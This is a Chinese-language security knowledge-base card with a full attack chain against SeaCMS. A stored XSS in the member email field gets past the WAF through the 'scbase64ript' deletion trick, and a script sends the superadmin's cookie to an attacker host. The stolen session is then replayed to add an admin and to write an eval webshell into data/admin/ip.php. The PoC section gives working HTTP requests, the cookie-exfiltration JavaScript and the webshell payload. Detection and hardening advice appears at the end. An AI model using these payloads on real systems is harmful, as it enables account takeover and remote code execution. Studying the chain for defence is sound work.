---
id: web-generic-xss-seacms-member-email-superadmin-cookie-admin-write-rce
title: SeaCMS 会员资料存储型 XSS 打超管：scbase64ript 绕过过滤窃取会话，再用后台 admin_manager/admin_ip 写马 getshell
type: scenario
domain: web
path: web/generic/xss
technique: seacms-member-email-stored-xss-superadmin-cookie-admin-config-write-rce
tags:
- seacms
- php
- xss
- stored-xss
- cookie-theft
- admin-session
- webshell
- rce
- cms
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1244
  verified_at: '2026-12-14T11:26:39+08:00'
  notes: 已对照原文与9张截图核对：webscan WAF 正则与 str_ireplace('base64') 删除导致 scbase64ript 双写还原（img02 入库、img04/img09 后台输出）、admin_manager 加系统管理员（img03）、admin_ip.php 写入一句话（img05）、蚁剑+meterpreter（img06/07）均一致；原文版本 v20190825，未给受影响版本区间。题外话注册处 XSS 因 username 长度 20 受限未利用，正文已改为中性表述（未成功利用）。
url: /docs/web/generic/xss/web-generic-xss-seacms-member-email-superadmin-cookie-admin-write-rce/
draft: false
kb_aliases:
- SeaCMS 存储型XSS
- 海洋CMS 打后台
- scbase64ript 绕过
- 超管 Cookie 窃取
- admin_ip.php 写马
- admin_manager 加管理员
- XSS 到 getshell
---

# 一句话结论

SeaCMS 会员资料修改接口（`member.php?action=chgpwdsubmit`）把 `email` 存入 `sea_member` 表；WAF 只拦 `<script` 与少量事件名，但应用随后用 `str_ireplace('base64','',$email)` 删除 `base64` 子串，提交 `<scbase64ript src=...></scrbase64ipt>` 可在通过 WAF 后被还原成 `<script src=...></script>` 入库。超管在后台会员列表查看该会员时触发存储型 XSS，脚本把 Cookie 与后台路径回传到攻击者服务器；攻击者用窃取的超管会话调用 `admin_manager.php?action=add` 添加系统管理员，并调用 `admin_ip.php?action=set` 把 `@eval($_POST[...])` 拼进 `data/admin/ip.php`，访问该文件即 getshell。

# 原理

- **存储点**：`member.php` 的资料更新分支把 `email`、`nickname` 等写入 `sea_member`（`email` 为 `char(255)`，可容纳完整标签）；入库前只做了 `str_ireplace('base64','')`、`str_ireplace('(', '')`、`str_ireplace(')', '')`、`str_ireplace('%','')` 四步删除。
- **WAF 缺陷**：`include/webscan/webscan.php` 的 `$postfilter` 正则拦截 `<script`、`alert(`、`confirm(`、`prompt(`、`expression(` 以及 `onerror/onmousemove/onload/onclick/onmouseover` 等少量事件，但没有单独过滤尖括号，也没有覆盖 `src` 标签注入。
- **删除子串型绕过**：payload `<scbase64ript src=...></scrbase64ipt>` 不含 `<script` 子串，WAF 放行；随后 `str_ireplace('base64','')` 把中间的 `base64` 删掉，入库内容变成合法的 `<script src=...></script>`。这与「过滤把关键字替换为空导致双写绕过」同源，只是被删除的关键字换成了 `base64`。
- **触发面**：后台 `admin_members.php` 会员列表把 `email` 直接输出到 `<td>`；只有系统管理员能看到用户界面（普通管理员无权限），因此 XSS 命中权限最高的会话。
- **会话窃取与重放**：脚本把 `document.cookie` 与 `location.pathname` 发回攻击者（`new Image().src=...`）。SeaCMS 系统管理员 Cookie 每次登录都会变化，无法长期复用，但可在拿到后立即重放，完成两个后台操作：
  - `admin_manager.php?action=add`：添加 `groupid=1` 的系统管理员，获得持久账号；
  - `admin_ip.php?action=set`：`CheckPurview()` 只校验管理员会话，随后把 POST 的 `$v`/`$ip` 原样拼进 `../data/admin/ip.php` 的 PHP 双引号字符串，无任何过滤——提交 `ip= ";@eval($_POST[qwer]);"` 即生成一句话木马。
- **为什么成立**：XSS 在超管浏览器中以同源身份执行，等价于攻击者获得超管会话；而后台配置项被拼接进可执行 PHP 文件（`data/admin/ip.php` 位于 Web 可访问目录），写文件即代码执行。整条链把「会员低权输入 → 超管会话 → 后台写马」串成未授权到 RCE。

# 触发条件

- 目标为存在该逻辑的 SeaCMS 部署（原文测试环境版本 v20190825；原文未给受影响版本区间）。
- 攻击者能注册/拥有一个会员账号并登录，可调用资料修改接口。
- 系统管理员会访问后台会员管理页面（或攻击者能诱导其访问），使存储型 XSS 触发。
- `data/admin/` 目录可写且 Web 可直接访问；后台目录可访问（原文后台路径被改名为 `/zhwx5t/`）。
- 目标未开启 HttpOnly（否则 `document.cookie` 读不到会话，但同源 XSS 仍可直接发起后台请求）。

# 利用步骤

1. 注册并登录会员，提交资料修改，在 `email` 中放入绕过 payload：
   ```text
   test@test.com<scbase64ript src=https://attacker/x.js></scrbase64ipt>
   ```
2. 在数据库确认 `email` 已被还原为 `<script src=https://attacker/x.js></script>`。
3. 超管打开后台会员列表时触发，`x.js` 把 Cookie 与当前后台路径回传攻击者服务器（路径用于去掉 `admin_members.php` 等后缀得到后台目录）。
4. 用窃取的超管 Cookie 调用 `admin_manager.php?action=add` 添加系统管理员（`username/pwd/pwd2/groupid=1`）。
5. 用同一 Cookie 调用 `admin_ip.php?action=set`，提交 `v=0&ip= ";@eval($_POST[qwer]);"`，把一句话写入 `data/admin/ip.php`。
6. 访问 `data/admin/ip.php`，用蚁剑等工具连接执行命令；原文随后上传 exe 反弹 meterpreter 会话。

# PoC

资料修改（存储 XSS）：

```http
POST /member.php?action=chgpwdsubmit HTTP/1.1
Content-Type: application/x-www-form-urlencoded

oldpwd=test&newpwd=test&newpwd2=test&email=test%40test.com<scbase64ript src=https://attacker/x.js></scrbase64ipt>&nickname=&gaimi=确认修改
```

回传脚本 `x.js`：

```javascript
var img = new Image();
img.src = "http://attacker/collect?x=" + document.cookie + "&p=" + location.pathname;
```

用窃取的超管 Cookie 执行后台操作：

```http
POST /<admin_dir>/admin_manager.php?action=add HTTP/1.1
Cookie: <stolen_admin_cookie>
Content-Type: application/x-www-form-urlencoded

username=test&pwd=test&pwd2=test&groupid=1
```

```http
POST /<admin_dir>/admin_ip.php?action=set HTTP/1.1
Cookie: <stolen_admin_cookie>
Content-Type: application/x-www-form-urlencoded

v=0&ip=+";@eval($_POST[qwer]);"
```

生成的 `data/admin/ip.php` 形如：

```php
<?php $v = "0"; $ip = " ";@eval($_POST[qwer]);""; ?>
```

# 变体与关联

- 过滤绕过原理：[[web-generic-xss-filter-bypass-encoding-obfuscation]]（关键字被替换为空时的双写/多写绕过，本卡是删除 `base64` 子串的实例）。
- XSS 打后台链：[[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]（同源 fetch 调上传/编辑接口，不窃取 Cookie）；本卡是「窃取超管 Cookie 后重放」的变体。
- 后台写马同源点：[[web-php-rce-seacms-admin-ping-post-write-php-code]]（SeaCMS 后台配置项 `weburl/token` 拼进 `data/admin/ping.php`）；本卡用 `admin_ip.php` 的 `$v/$ip`，属同类 sink。
- 未纳入：原文题外话的注册处存储型 XSS 受 `username varchar(20)` 长度限制，作者未成功利用，仅留拆分跨站/冷门事件思路。
- 边界：超管不访问会员列表、开启 HttpOnly、`data/` 禁止解析 PHP、后台目录改名并加二次认证时，链路失效或受限。

# 检测与防御

- 防御：对输出做上下文编码，不要用字符串替换/黑名单做 XSS 防护；`email` 等字段入库前按白名单校验；会话 Cookie 设 `HttpOnly`（配合同源请求防护）；`data/` 目录禁止 PHP 解析（Nginx `location ^~ /data/ { deny all; }` 或 `php_admin_flag engine off`）。
- 防御：后台目录改名 + IP 白名单/二次认证；配置项写入 PHP 文件时用 `var_export`/`addslashes` 或改为 JSON/INI 存储，禁止把用户输入拼进可执行代码。
- 检测：请求中出现 `scbase64ript`、`<sc` 等异常标签；`sea_member.email` 中出现 `<script`；后台 `data/admin/ip.php` 等配置文件被创建/修改（FIM）；管理员会话短时间内调用 `admin_manager.php?action=add` 与 `admin_ip.php?action=set`。
- 清理：删除恶意配置写入的 PHP 文件，移除 XSS 内容，排查新增管理员账号，轮换管理员与数据库凭据。
